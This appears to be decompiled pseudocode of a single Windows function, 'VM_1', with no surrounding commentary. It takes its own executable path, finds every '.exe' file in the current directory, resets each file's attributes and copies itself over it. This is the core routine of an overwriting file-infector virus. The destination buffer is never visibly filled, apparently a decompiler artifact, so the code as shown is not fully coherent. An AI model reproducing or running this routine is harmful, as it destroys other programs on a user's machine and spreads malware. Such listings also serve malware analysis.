int VM_1()
{
    unsigned int *v0;  // [bp-0x390]
    unsigned int v1;  // [bp-0x384]
    char v3;  // [bp-0x35c]
    char v4;  // [bp-0x330]
    char v5;  // [bp-0x10c]
    unsigned int *v7;  // eax
    unsigned int v9;  // eax

    GetModuleFileNameW(NULL, &v5, 0x100);
    v7 = FindFirstFileW(L"*.exe", &v3);
    v0 = v7;
    if (v7 == -1)
        return 1;
    SetFileAttributesW(&v4, 128);
    while (true)
    {
        CopyFileW(&v5, &v4, 0);
        v9 = FindNextFileW(v0, &v3);
        v1 = v9;
        if (!v9)
            break;
        SetFileAttributesW(&v4, 128);
    }
    return v1;
}
